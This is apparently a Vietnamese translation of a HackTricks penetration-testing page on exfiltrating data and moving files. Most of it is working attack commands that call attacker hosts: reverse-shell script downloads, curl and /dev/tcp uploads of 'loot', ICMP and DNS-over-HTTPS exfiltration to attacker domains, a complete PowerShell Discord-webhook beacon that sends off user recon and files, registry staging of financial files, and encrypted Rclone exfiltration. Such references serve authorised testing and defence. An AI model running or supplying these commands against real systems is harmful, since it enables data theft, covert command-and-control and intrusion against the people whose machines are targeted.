# <span class="translation-source-anchor" id="exfiltration"></span>Rò rỉ dữ liệu

{{#include ../banners/hacktricks-training.md}}

> [!TIP]
> Để xem ví dụ từ đầu đến cuối về việc tập hợp dữ liệu đánh cắp tại `C:\Users\Public` và rò rỉ dữ liệu bằng Rclone để mô phỏng các bản sao lưu hợp pháp, hãy xem quy trình bên dưới.

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/dll-hijacking/advanced-html-staged-dll-sideloading.md
{{#endref}}

## <span class="translation-source-anchor" id="commonly-whitelisted-domains-to-exfiltrate-information"></span>Các miền thường được đưa vào danh sách cho phép để rò rỉ thông tin

Kiểm tra [https://lots-project.com/](https://lots-project.com/) để tìm các miền thường được đưa vào danh sách cho phép có thể bị lạm dụng

## <span class="translation-source-anchor" id="copypaste-base64"></span>Sao chép\&Dán Base64

**Linux**

```bash
base64 -w0 <file> #Encode file
base64 -d file #Decode file
```

**Windows**

```
certutil -encode payload.dll payload.b64
certutil -decode payload.b64 payload.dll
```

## HTTP

**Linux**

```bash
wget 10.10.14.14:8000/tcp_pty_backconnect.py -O /dev/shm/.rev.py
wget 10.10.14.14:8000/tcp_pty_backconnect.py -P /dev/shm
curl 10.10.14.14:8000/shell.py -o /dev/shm/shell.py
fetch 10.10.14.14:8000/shell.py #FreeBSD
```

**Windows**

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64
bitsadmin /transfer transfName /priority high http://example.com/examplefile.pdf C:\downloads\examplefile.pdf

#PS
(New-Object Net.WebClient).DownloadFile("http://10.10.14.2:80/taskkill.exe","C:\Windows\Temp\taskkill.exe")
Invoke-WebRequest "http://10.10.14.2:80/taskkill.exe" -OutFile "taskkill.exe"
wget "http://10.10.14.2/nc.bat.exe" -OutFile "C:\ProgramData\unifivideo\taskkill.exe"

Import-Module BitsTransfer
Start-BitsTransfer -Source $url -Destination $output
#OR
Start-BitsTransfer -Source $url -Destination $output -Asynchronous
```

### <span class="translation-source-anchor" id="upload-files"></span>Tải tệp lên

- [**SimpleHttpServerWithFileUploads**](https://gist.github.com/UniIsland/3346170)
- [**SimpleHttpServer in GET và POST (cả headers)**](https://gist.github.com/carlospolop/209ad4ed0e06dd3ad099e2fd0ed73149)
- Mô-đun Python [uploadserver](https://pypi.org/project/uploadserver/):

```bash
# Listen to files
python3 -m pip install --user uploadserver
python3 -m uploadserver
# With basic auth:
# python3 -m uploadserver --basic-auth hello:world

# Send a file
curl -X POST http://HOST/upload -H -F 'files=@file.txt'
# With basic auth:
# curl -X POST http://HOST/upload -H -F 'files=@file.txt' -u hello:world
```

### <span class="translation-source-anchor" id="https-server"></span>**Máy chủ HTTPS**

```python
# from https://gist.github.com/dergachev/7028596
# taken from http://www.piware.de/2011/01/creating-an-https-server-in-python/
# generate server.xml with the following command:
#    openssl req -new -x509 -keyout server.pem -out server.pem -days 365 -nodes
# run as follows:
#    python simple-https-server.py
# then in your browser, visit:
#    https://localhost:443

### PYTHON 2
import BaseHTTPServer, SimpleHTTPServer
import ssl

httpd = BaseHTTPServer.HTTPServer(('0.0.0.0', 443), SimpleHTTPServer.SimpleHTTPRequestHandler)
httpd.socket = ssl.wrap_socket (httpd.socket, certfile='./server.pem', server_side=True)
httpd.serve_forever()
###

### PYTHON3
from http.server import HTTPServer, BaseHTTPRequestHandler
import ssl

httpd = HTTPServer(('0.0.0.0', 443), BaseHTTPRequestHandler)
httpd.socket = ssl.wrap_socket(httpd.socket, certfile="./server.pem", server_side=True)
httpd.serve_forever()
###

### USING FLASK
from flask import Flask, redirect, request
from urllib.parse import quote
app = Flask(__name__)
@app.route('/')
def root():
    print(request.get_json())
    return "OK"
if __name__ == "__main__":
    app.run(ssl_context='adhoc', debug=True, host="0.0.0.0", port=8443)
###
```

### HTTP/3 / QUIC

Nếu các biện pháp kiểm soát lưu lượng ra được tinh chỉnh để kiểm tra **TCP/443** truyền thống nhưng lại ít hạn chế với **UDP/443**, việc ép sử dụng **HTTP/3** có thể chuyển luồng truyền sang **QUIC** thay vì TLS-over-TCP. Điểm cuối của kẻ tấn công cần hỗ trợ HTTP/3 nguyên bản (ví dụ: reverse proxy hoặc điểm cuối tải lên đã quảng bá `Alt-Svc: h3`).

```bash
# Strict: fail if QUIC/H3 is not available
curl --http3-only -T loot.7z https://attacker-h3.example/upload

# Opportunistic: prefer H3, but fall back to h2/h1 if QUIC fails
curl --http3 -T loot.7z https://attacker-h3.example/upload

# Learn the server's Alt-Svc advertisement and reuse it
curl --alt-svc /tmp/altsvc.cache https://attacker-h3.example/
curl --alt-svc /tmp/altsvc.cache -T loot.7z https://attacker-h3.example/upload
```

Một bài nghiên cứu năm 2025 (QUIC-Exfil) phát hiện rằng các header được mã hóa và việc thay đổi địa chỉ động của QUIC có thể khiến việc phát hiện hoạt động lọc dữ liệu ở cấp tường lửa khó hơn so với các kênh dựa trên TLS hoặc DNS, đồng thời chứng minh một phương thức sử dụng địa chỉ do máy chủ ưu tiên để ngụy trang hoạt động lọc dữ liệu thành quá trình di chuyển kết nối phía máy chủ.<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="pre-signed--delegated-object-storage-uploads"></span>Tải lên bộ nhớ đối tượng bằng URL ký sẵn / ủy quyền

Khi bạn có thể tạo hoặc lấy được một **URL đã ký** có thời hạn ngắn, máy nạn nhân chỉ cần một ứng dụng khách HTTPS thông thường. Cách này tránh phải cài đặt SDK đám mây hoặc thông tin xác thực dài hạn trên máy chủ.<sup>[[8]](#references)</sup> Cách này cũng có thể hòa lẫn vào lưu lượng bộ nhớ đối tượng phổ biến.

**Linux / macOS (AWS S3 `PUT` ký sẵn)**

```bash
curl -X PUT -T loot.7z \
  -H 'Content-Type: application/octet-stream' \
  'https://bucket.s3.amazonaws.com/case123/loot.7z?<presigned-query>'
```

**Windows PowerShell (AWS S3 `PUT` được ký trước)**

```powershell
Invoke-WebRequest -Method Put -InFile .\loot.7z `
  -ContentType 'application/octet-stream' `
  -Uri $presignedUrl
```

**URL SAS của Azure Blob**

```bash
curl -X PUT --data-binary @loot.7z \
  -H 'x-ms-blob-type: BlockBlob' \
  -H 'Content-Type: application/octet-stream' \
  'https://acct.blob.core.windows.net/container/loot.7z?<sas>'
```

Ghi chú:
- URL ký trước / token SAS thường giới hạn **đường dẫn**, **phương thức HTTP** và **thời hạn hết hiệu lực**.<sup>[[8]](#references)[[10]](#references)</sup>
- Đối với Azure Blob `Put Blob`, bắt buộc phải có `x-ms-blob-type: BlockBlob`.<sup>[[10]](#references)</sup>
- Mẫu này hoạt động tốt với `curl`, `Invoke-WebRequest` hoặc bất kỳ implant tùy chỉnh nào có thể gửi một yêu cầu HTTPS `PUT` thô.

### goshs

[goshs](https://github.com/patrickhener/goshs) là một công cụ thay thế dạng tệp nhị phân đơn lẻ cho `python3 -m http.server`.<sup>[[4]](#references)</sup>
Công cụ này hỗ trợ tải lên, tải xuống, WebDAV, SFTP, SMB, TLS, xác thực, liên kết chia sẻ và các tính năng cộng tác OOB (DNS, SMTP, thu thập hash NTLM).<sup>[[4]](#references)</sup>

```bash
# Serve current directory on port 8000
goshs

# Serve with HTTPS (self-signed)
goshs -s -ss

# Serve with basic auth
goshs -b user:password

# Upload-only mode
goshs -uo

# Read-only mode
goshs -ro

# Capture SMB NTLM hashes
goshs -smb -smb-domain CORP

# DNS callback server
goshs -dns -dns-ip 10.10.10.10

# SMTP callback server
goshs -smtp -smtp-domain [REDACTED]

# Tunnel via localhost.run (no port forwarding needed)
goshs -tunnel
```

## <span class="translation-source-anchor" id="webhooks-discordslackteams-for-c2--data-exfiltration"></span>Webhook (Discord/Slack/Teams) cho C2 và trích xuất dữ liệu

Webhook là các endpoint HTTPS chỉ ghi, chấp nhận JSON và các phần tệp tùy chọn. Chúng thường được cho phép truy cập đến các miền SaaS đáng tin cậy và không yêu cầu OAuth/khóa API, khiến chúng hữu ích cho việc beaconing và trích xuất dữ liệu với ít rào cản.<sup>[[5]](#references)[[6]](#references)</sup>

Ý tưởng chính:
- Endpoint: Discord sử dụng https://discord.com/api/webhooks/<id>/<token>
- POST multipart/form-data với một phần có tên payload_json chứa {"content":"..."} và các phần tệp tùy chọn có tên file.
- Mẫu vòng lặp của operator: beacon định kỳ -> trinh sát thư mục -> trích xuất tệp mục tiêu -> kết xuất dữ liệu trinh sát -> ngủ. HTTP 204 NoContent/200 OK xác nhận đã gửi thành công.

PoC PowerShell (Discord):

```powershell
# 1) Configure webhook and optional target file
$webhook = "https://discord.com/api/webhooks/YOUR_WEBHOOK_HERE"
$target  = Join-Path $env:USERPROFILE "Documents\SENSITIVE_FILE.bin"

# 2) Reuse a single HttpClient
$client = [System.Net.Http.HttpClient]::new()

function Send-DiscordText {
    param([string]$Text)
    $payload = @{ content = $Text } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($payload, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] text -> $($resp.StatusCode)"
}

function Send-DiscordFile {
    param([string]$Path, [string]$Name)
    if (-not (Test-Path $Path)) { return }
    $bytes = [System.IO.File]::ReadAllBytes($Path)
    $fileContent = New-Object System.Net.Http.ByteArrayContent(,$bytes)
    $fileContent.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::Parse("application/octet-stream")
    $json = @{ content = ":package: file exfil: $Name" } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($json, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $mp.Add($fileContent, "file", $Name)
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] file $Name -> $($resp.StatusCode)"
}

# 3) Beacon/recon/exfil loop
$ctr = 0
while ($true) {
    $ctr++
    # Beacon
    $beacon = "━━━━━━━━━━━━━━━━━━`n:satellite: Beacon`n```User: $env:USERNAME`nHost: $env:COMPUTERNAME```"
    Send-DiscordText -Text $beacon

    # Every 2nd: quick folder listing
    if ($ctr % 2 -eq 0) {
        $dirs = @("Documents","Desktop","Downloads","Pictures")
        $acc = foreach ($d in $dirs) {
            $p = Join-Path $env:USERPROFILE $d
            $items = Get-ChildItem -Path $p -ErrorAction SilentlyContinue | Select-Object -First 3 -ExpandProperty Name
            if ($items) { "`n$d:`n - " + ($items -join "`n - ") }
        }
        Send-DiscordText -Text (":file_folder: **User Dirs**`n━━━━━━━━━━━━━━━━━━`n```" + ($acc -join "") + "```")
    }

    # Every 3rd: targeted exfil
    if ($ctr % 3 -eq 0) { Send-DiscordFile -Path $target -Name ([IO.Path]::GetFileName($target)) }

    # Every 4th: basic recon
    if ($ctr % 4 -eq 0) {
        $who = whoami
        $ip  = ipconfig | Out-String
        $tmp = Join-Path $env:TEMP "recon.txt"
        "whoami:: $who`r`nIPConfig::`r`n$ip" | Out-File -FilePath $tmp -Encoding utf8
        Send-DiscordFile -Path $tmp -Name "recon.txt"
    }

    Start-Sleep -Seconds 20
}
```

Ghi chú:
- Các mẫu tương tự cũng áp dụng cho những nền tảng cộng tác khác (Slack/Teams) sử dụng webhook gửi đến; hãy điều chỉnh URL và lược đồ JSON cho phù hợp.
- Để biết về DFIR đối với các tạo tác bộ nhớ đệm Discord Desktop và khôi phục webhook/API, xem trang liên quan bên dưới.<sup>[[7]](#references)</sup>

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/discord-cache-forensics.md
{{#endref}}

## <span class="translation-source-anchor" id="registry-artifacts-as-a-return-channel"></span>Tạo tác Registry làm kênh hồi đáp

Khi mã đã thực thi trong một worker dựng bản dựng hoặc tài liệu và có thể xác thực với registry gói, bản thân registry có thể làm kênh hồi đáp. Trong các ví dụ GemStuffer, một payload đã tạo **gem mới** chứa các tệp phản hồi được lấy về và tìm cách đẩy nó qua `/api/v1/gems` của RubyGems; một payload khác ghi phản hồi được lấy về vào `README.md`, gỡ loader `.yardopts` rồi tìm cách phát hành **phiên bản mới của chính gem đó**. Điều này khác với một hook tại thời điểm cài đặt và đòi hỏi thông tin xác thực phát hành hợp lệ cùng quyền truy cập registry ra bên ngoài.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

Một biến thể thứ hai sử dụng **cấu hình webhook của registry làm nơi lưu trữ**, chứ không phải làm callback gửi ra ngoài. Nó nén phản hồi bằng zlib, mã hóa bằng Base64 an toàn cho URL, bỏ phần padding và chia thành các đoạn URL được đánh số, mỗi đoạn dài tối đa 220 ký tự. Với một khóa được phép quản lý webhook, `POST /api/v1/web_hooks` chấp nhận `gem_name` và `url`; `GET /api/v1/web_hooks.json` liệt kê các URL đã lưu cho tài khoản đó. Các đoạn được đánh số cùng một dấu kết thúc cho phép người đọc được ủy quyền tái dựng dữ liệu. Máy chủ `example.com` trong ví dụ chỉ là phần giữ chỗ bên trong giá trị đã lưu, không phải bằng chứng về một endpoint C2 đang hoạt động hay việc gửi dữ liệu thành công.<sup>[[13]](#references)[[14]](#references)</sup>

```text
POST /api/v1/web_hooks   gem_name=<owned-gem>&url=https://example.com/A000/<chunk>/
GET  /api/v1/web_hooks.json   # read stored URLs using the same account's key
```

Đối với [đường thực thi `.yardopts` ban đầu của YARD](../pentesting-web/dependency-confusion.md#related-pattern-package-controlled-documentation-builds), kênh registry chỉ là một khả năng sau khi thực thi. Cần quan sát riêng một `POST` thành công hoặc một tạo tác có thể đọc được xuất hiện sau đó; các mẫu được trích dẫn chủ yếu cho thấy các nỗ lực xuất bản và đăng ký.<sup>[[12]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="windows-registry-values-for-staging-and-return"></span>Giá trị Windows Registry dùng để dàn dựng và trả kết quả

Khi có quyền thực thi mã trên máy chủ Windows và quyền ghi khóa HKLM, có thể dàn dựng nội dung tệp trong các giá trị `REG_SZ` thay vì tạo các tệp riêng. Trong quy trình được báo cáo, PowerShell chọn tối đa 40 tệp dựa trên phần mở rộng và kích thước, mã hóa chúng bằng Base64, rồi lưu đường dẫn ban đầu và nội dung đã mã hóa của từng tệp vào một giá trị được đánh số bên dưới `HKLM:\SOFTWARE`. Quy trình này cũng ghi một giá trị đếm. Đây là **dàn dựng cục bộ**, chứ không phải hành vi rò rỉ dữ liệu thông qua chính registry; báo cáo mô tả các bản sao SMB riêng biệt và một lần tải lên HTTP.<sup>[[15]](#references)</sup>

Báo cáo tương tự mô tả một nỗ lực riêng biệt nhằm lấy thông tin xác thực sao lưu, được thực hiện thông qua DCOM/CIM và sử dụng Remote Registry để trả kết quả từ `HKLM\SOFTWARE\VC31`. Kết quả của nỗ lực này chưa rõ. Ví dụ rút gọn bên dưới minh họa kiểu dàn dựng tệp tài chính, chứ không phải đường trả kết quả trước đó.<sup>[[15]](#references)</sup>

```powershell
$files = Get-ChildItem '<share>' -Recurse -File | Where-Object {
    $_.Length -gt 0 -and $_.Length -lt 700KB -and
    $_.Extension -match '\.(txt|csv|xls|xlsx|pdf|docx)$'
} | Select-Object -First 40
$n = 0
foreach ($f in $files) {
    $n++
    $b64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes($f.FullName))
    if ($b64.Length -lt 900000) {
        New-ItemProperty -Path HKLM:\SOFTWARE -Name ('FIN{0:D3}' -f $n) -Value ($f.FullName + '|' + $b64) -PropertyType String -Force | Out-Null
    }
}
New-ItemProperty -Path HKLM:\SOFTWARE -Name FINCOUNT -Value $n -PropertyType String -Force | Out-Null
```

Tên giá trị là tùy ý. Trong mẫu này, bộ đếm tăng **trước khi** kiểm tra kích thước đã mã hóa. Script được báo cáo cũng đã bỏ qua các lỗi ghi. Vì vậy, `FINCOUNT` ghi lại số tệp được xem xét, không nhất thiết là số giá trị đã được ghi; hãy kiểm tra xem những giá trị nào thực sự tồn tại.<sup>[[15]](#references)</sup> Để biết một đường dẫn trả về khác, xem [Truy xuất đầu ra WMI bằng Impacket](../windows-hardening/lateral-movement/wmiexec.md#impacket-wmi-output-retrieval).

## <span class="translation-source-anchor" id="rclone-cloudobject-storage-exfiltration"></span>Rclone (đánh cắp dữ liệu qua đám mây/lưu trữ đối tượng)

Các operator hiện đại thường **tập kết dữ liệu đánh cắp cục bộ** rồi dùng [Rclone](https://rclone.org/) để khiến việc truyền dữ liệu trông giống như một tác vụ sao lưu hoặc đồng bộ thông thường. Một mẫu thực tế là:

1. Một remote thông thường (`s3`, `webdav`, `drive`, `mega`, ...)
2. Một lớp bọc `crypt` để **mã hóa nội dung và tên tệp ở phía client**
3. Một lớp bọc `chunker` tùy chọn nếu nhà cung cấp áp đặt giới hạn kích thước đối tượng hoặc bạn muốn các đơn vị tải lên nhỏ hơn

```bash
# 1) Create the storage backend remote (interactive)
rclone config              # ex: remote

# 2) Wrap it with client-side encryption
rclone config              # ex: secret -> remote:path

# 3) Optional: create a chunker overlay for large objects
rclone config              # ex: overlay -> secret:

# 4) Upload staged data
rclone copy /loot secret:$(hostname)-$(date +%F) \
  --transfers 2 --checkers 2 --bwlimit 4M
# If you created the chunker wrapper, upload to overlay:... instead
```

Ghi chú:
- `crypt` có thể mã hóa cả nội dung lẫn tên tệp.<sup>[[3]](#references)</sup>
- `chunker` tự động chia các tệp lớn thành nhiều phần và ghép chúng lại khi tải xuống.<sup>[[11]](#references)</sup>
- `rclone.conf` lưu trữ bí mật `crypt` ở dạng **được làm mờ**, không phải biện pháp bảo vệ mạnh khi lưu trữ.<sup>[[3]](#references)</sup> Với các thao tác ngắn hạn, hãy ưu tiên dùng tệp cấu hình tạm chuyên dụng và xóa tệp đó sau khi hoàn tất. Nếu phải giữ tệp lâu hơn, hãy ưu tiên xử lý cấu hình được mã hóa (`RCLONE_CONFIG_PASS` / `--password-command`) thay vì để trần `rclone.conf` trên đĩa.<sup>[[11]](#references)</sup>
- Nếu mục tiêu đã đồng bộ **OneDrive**, **Google Drive** hoặc **Dropbox**, việc sao chép dữ liệu thu được vào thư mục đã đồng bộ có thể tận dụng ứng dụng khách đã được phê duyệt sẵn thay vì thả xuống một tệp nhị phân truyền dữ liệu mới.

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/local-cloud-storage.md
{{#endref}}

## FTP

### <span class="translation-source-anchor" id="ftp-server-python"></span>Máy chủ FTP (python)

```bash
pip3 install pyftpdlib
python3 -m pyftpdlib -p 21
```

### <span class="translation-source-anchor" id="ftp-server-nodejs"></span>Máy chủ FTP (NodeJS)

```
sudo npm install -g ftp-srv --save
ftp-srv ftp://0.0.0.0:9876 --root /tmp
```

### <span class="translation-source-anchor" id="ftp-server-pure-ftp"></span>Máy chủ FTP (pure-ftp)

```bash
apt-get update && apt-get install pure-ftp
```

```bash
#Run the following script to configure the FTP server
#!/bin/bash
groupadd ftpgroup
useradd -g ftpgroup -d /dev/null -s /etc ftpuser
pure-pwd useradd fusr -u ftpuser -d /ftphome
pure-pw mkdb
cd /etc/pure-ftpd/auth/
ln -s ../conf/PureDB 60pdb
mkdir -p /ftphome
chown -R ftpuser:ftpgroup /ftphome/
/etc/init.d/pure-ftpd restart
```

### <span class="translation-source-anchor" id="windows-client"></span>**Windows** máy khách

```bash
#Work well with python. With pure-ftp use fusr:ftp
echo open 10.11.0.41 21 > ftp.txt
echo USER anonymous >> ftp.txt
echo anonymous >> ftp.txt
echo bin >> ftp.txt
echo GET mimikatz.exe >> ftp.txt
echo bye >> ftp.txt
ftp -n -v -s:ftp.txt
```

## SMB

Kali làm máy chủ

```bash
kali_op1> impacket-smbserver -smb2support kali `pwd` # Share current directory
kali_op2> smbserver.py -smb2support name /path/folder # Share a folder
#For new Win10 versions
impacket-smbserver -smb2support -user test -password test test `pwd`
```

Hoặc tạo một SMB share **bằng samba**:

```bash
apt-get install samba
mkdir /tmp/smb
chmod 777 /tmp/smb
#Add to the end of /etc/samba/smb.conf this:
[public]
    comment = Samba on Ubuntu
    path = /tmp/smb
    read only = no
    browsable = yes
    guest ok = Yes
#Start samba
service smbd restart
```

Windows

```bash
CMD-Wind> \\10.10.14.14\path\to\exe
CMD-Wind> net use z: \\10.10.14.14\test /user:test test #For SMB using credentials

WindPS-1> New-PSDrive -Name "new_disk" -PSProvider "FileSystem" -Root "\\10.10.14.9\kali"
WindPS-2> cd new_disk:
```

### goshs
[goshs](https://github.com/patrickhener/goshs) là một giải pháp thay thế dạng tệp nhị phân đơn, phục vụ tệp qua SMB và thu thập hash NTLM từ các máy khách kết nối.<sup>[[4]](#references)</sup>

```bash
# Start SMB server with NTLM hash capture
goshs -smb -smb-domain CORP

# Also works for plain HTTP file serving
goshs
```

## SCP

Kẻ tấn công phải đang chạy SSHd.

```bash
scp <username>@<Attacker_IP>:<directory>/<filename>
```

## SSHFS

Nếu nạn nhân có SSH, kẻ tấn công có thể gắn kết một thư mục từ máy nạn nhân sang máy của kẻ tấn công.

```bash
sudo apt-get install sshfs
sudo mkdir /mnt/sshfs
sudo sshfs -o allow_other,default_permissions <Target username>@<Target IP address>:<Full path to folder>/ /mnt/sshfs/
```

## NC

```bash
nc -lvnp 4444 > new_file
nc -vn <IP> 4444 < exfil_file
```

## /dev/tcp

### <span class="translation-source-anchor" id="download-file-from-victim"></span>Tải tệp từ nạn nhân

```bash
nc -lvnp 80 > file #Inside attacker
cat /path/file > /dev/tcp/10.10.10.10/80 #Inside victim
```

### <span class="translation-source-anchor" id="upload-file-to-victim"></span>Tải tệp lên máy nạn nhân

```bash
nc -w5 -lvnp 80 < file_to_send.txt # Inside attacker
# Inside victim
exec 6< /dev/tcp/10.10.10.10/4444
cat <&6 > file.txt
```

cảm ơn **@BinaryShadow\_**

## **ICMP**

```bash
# To exfiltrate the content of a file via pings you can do:
xxd -p -c 4 /path/file/exfil | while read line; do ping -c 1 -p $line <IP attacker>; done
#This will 4bytes per ping packet (you could probably increase this until 16)
```

```python
from scapy.all import *
#This is ippsec receiver created in the HTB machine Mischief
def process_packet(pkt):
    if pkt.haslayer(ICMP):
        if pkt[ICMP].type == 0:
            data = pkt[ICMP].load[-4:] #Read the 4bytes interesting
            print(f"{data.decode('utf-8')}", flush=True, end="")

sniff(iface="tun0", prn=process_packet)
```

## <span class="translation-source-anchor" id="dns-over-https-doh"></span>DNS qua HTTPS (DoH)

Nếu DNS UDP/53 truyền thống dễ bị phát hiện hoặc bị chặn nhưng lưu lượng HTTPS đi ra ngoài nhìn chung được cho phép, có thể đóng gói kiểu thức tuồn dữ liệu qua nhãn DNS thông thường bên trong các yêu cầu **DoH** gửi đến một bộ phân giải công khai. Giữ mỗi nhãn thấp hơn nhiều so với giới hạn 63 byte của DNS và sử dụng bảng chữ cái an toàn cho DNS như Base32.

```bash
# Encode -> split into DNS-safe labels -> send via DoH
base32 -w0 /tmp/loot.bin | tr -d '=' | tr 'A-Z' 'a-z' | fold -w32 | \
  nl -nrz -w4 -s. | while read chunk; do
    curl --http2 -s \
      -H 'accept: application/dns-json' \
      "https://dns.google/resolve?name=${chunk}.exf.attacker.tld&type=TXT" \
      >/dev/null
  done
```

Trên máy chủ DNS có thẩm quyền cho `exf.attacker.tld`, hãy sắp xếp các truy vấn theo tiền tố số và tái tạo luồng Base32. Cách này giữ cho lưu lượng truyền nằm trong HTTPS đến trình phân giải, thay vì dùng DNS UDP/53 kiểu cổ điển.<sup>[[2]](#references)</sup>

Để tìm các công cụ tạo đường hầm DNS hai chiều đầy đủ chức năng (`iodine`, `dnscat2`, v.v.), hãy xem [trang về tunneling](tunneling-and-port-forwarding.md).

## **SMTP**

Nếu bạn có thể gửi dữ liệu đến một máy chủ SMTP, bạn có thể tạo một máy chủ SMTP để nhận dữ liệu bằng python:

```bash
sudo python -m smtpd -n -c DebuggingServer :25
```

### goshs

[goshs](https://github.com/patrickhener/goshs) có thể nhanh chóng khởi chạy một máy chủ SMTP để bắt các callback email trong các tình huống đánh cắp dữ liệu ngoài băng tần (OOB).<sup>[[4]](#references)</sup>

```bash
# Start SMTP callback server
goshs -smtp -smtp-domain [REDACTED]
```

Email nhận được và các callback được hiển thị trực tiếp trong đầu ra terminal.
Có thể kết hợp với máy chủ callback DNS để bao phủ OOB đầy đủ:

```bash
# DNS + SMTP combined
goshs -dns -dns-ip 10.10.10.10 -smtp -smtp-domain [REDACTED]
```

## TFTP

Theo mặc định trong XP và 2003 (ở các phiên bản khác, cần thêm rõ ràng trong quá trình cài đặt)

Trong Kali, **khởi động máy chủ TFTP**:

```bash
#I didn't get this options working and I prefer the python option
mkdir /tftp
atftpd --daemon --port 69 /tftp
cp /path/tp/nc.exe /tftp
```

**Máy chủ TFTP bằng Python:**

```bash
pip install ptftpd
ptftpd -p 69 tap0 . # ptftp -p <PORT> <IFACE> <FOLDER>
```

Trên **máy nạn nhân**, kết nối đến máy chủ Kali:

```bash
tftp -i <KALI-IP> get nc.exe
```

## PHP

Tải xuống một tệp bằng một dòng lệnh PHP:

```bash
echo "<?php file_put_contents('nameOfFile', fopen('http://192.168.1.102/file', 'r')); ?>" > down2.php
```

## VBScript

```bash
Attacker> python -m SimpleHTTPServer 80
```

**Nạn nhân**

```bash
echo strUrl = WScript.Arguments.Item(0) > wget.vbs
echo StrFile = WScript.Arguments.Item(1) >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DEFAULT = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PRECONFIG = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DIRECT = 1 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PROXY = 2 >> wget.vbs
echo Dim http, varByteArray, strData, strBuffer, lngCounter, fs, ts >> wget.vbs
echo Err.Clear >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set http = CreateObject("WinHttp.WinHttpRequest.5.1") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("WinHttp.WinHttpRequest") >> wget.vbs
echo If http Is Nothing Then Set http =CreateObject("MSXML2.ServerXMLHTTP") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("Microsoft.XMLHTTP") >> wget.vbs
echo http.Open "GET", strURL, False >> wget.vbs
echo http.Send >> wget.vbs
echo varByteArray = http.ResponseBody >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set fs = CreateObject("Scripting.FileSystemObject") >> wget.vbs
echo Set ts = fs.CreateTextFile(StrFile, True) >> wget.vbs
echo strData = "" >> wget.vbs
echo strBuffer = "" >> wget.vbs
echo For lngCounter = 0 to UBound(varByteArray) >> wget.vbs
echo ts.Write Chr(255 And Ascb(Midb(varByteArray,lngCounter + 1, 1))) >> wget.vbs
echo Next >> wget.vbs
echo ts.Close >> wget.vbs
```

```bash
cscript wget.vbs http://10.11.0.5/evil.exe evil.exe
```

## Debug.exe

Chương trình `debug.exe` không chỉ cho phép kiểm tra các tệp nhị phân mà còn có **khả năng dựng lại chúng từ mã hex**. Điều này có nghĩa là khi cung cấp mã hex của một tệp nhị phân, `debug.exe` có thể tạo ra tệp nhị phân đó. Tuy nhiên, cần lưu ý rằng debug.exe có **giới hạn chỉ có thể hợp dịch các tệp có kích thước tối đa 64 kb**.<sup>[[1]](#references)</sup>

```bash
# Reduce the size
upx -9 nc.exe
wine exe2bat.exe nc.exe nc.txt
```

Sau đó sao chép-dán văn bản vào windows-shell và một tệp có tên nc.exe sẽ được tạo.

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Chuyển tệp sang Windows](https://chryzsh.gitbooks.io/pentestbook/content/transfering_files_to_windows.html)
- [2] [Google Public DNS - DNS-over-HTTPS (DoH)](https://developers.google.com/speed/public-dns/docs/doh)
- [3] [Backend `crypt` của Rclone](https://rclone.org/crypt/)
- [4] [goshs](https://github.com/patrickhener/goshs)
- [5] [Discord làm C2 và bằng chứng lưu trong bộ nhớ đệm còn sót lại](https://www.pentestpartners.com/security-blog/discord-as-a-c2-and-the-cached-evidence-left-behind/)
- [6] [Discord Webhooks – Thực thi Webhook](https://discord.com/developers/docs/resources/webhook#execute-webhook)
- [7] [Bộ công cụ pháp chứng Discord (trình phân tích bộ nhớ đệm)](https://github.com/jwdfir/discord_cache_parser)
- [8] [Tải đối tượng lên bằng URL được ký trước - Amazon S3](https://docs.aws.amazon.com/AmazonS3/latest/userguide/PresignedUrlUploadObject.html)
- [9] [QUIC-Exfil: Khai thác tính năng Địa chỉ ưu tiên của máy chủ trong QUIC để thực hiện các cuộc tấn công đánh cắp dữ liệu](https://arxiv.org/abs/2505.05292)
- [10] [Put Blob (REST API) - Azure Storage](https://learn.microsoft.com/en-us/rest/api/storageservices/put-blob)
- [11] [Tài liệu Rclone](https://rclone.org/docs/#configuration-encryption)
- [12] [RubyHack – Điều tra RubyGems và RubyDoc](https://www.rubyhack.ai/)
- [13] [Nghiên cứu bảo mật JFrog – Phân tích GemStuffer](https://research.jfrog.com/post/gemstuffer-openai-rubygems)
- [14] [API RubyGems.org – Các phương thức gem và webhook](https://guides.rubygems.org/rubygems-org-api/)
- [15] [Bitdefender – 3AM tấn công các trường học châu Âu](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)

{{#include ../banners/hacktricks-training.md}}
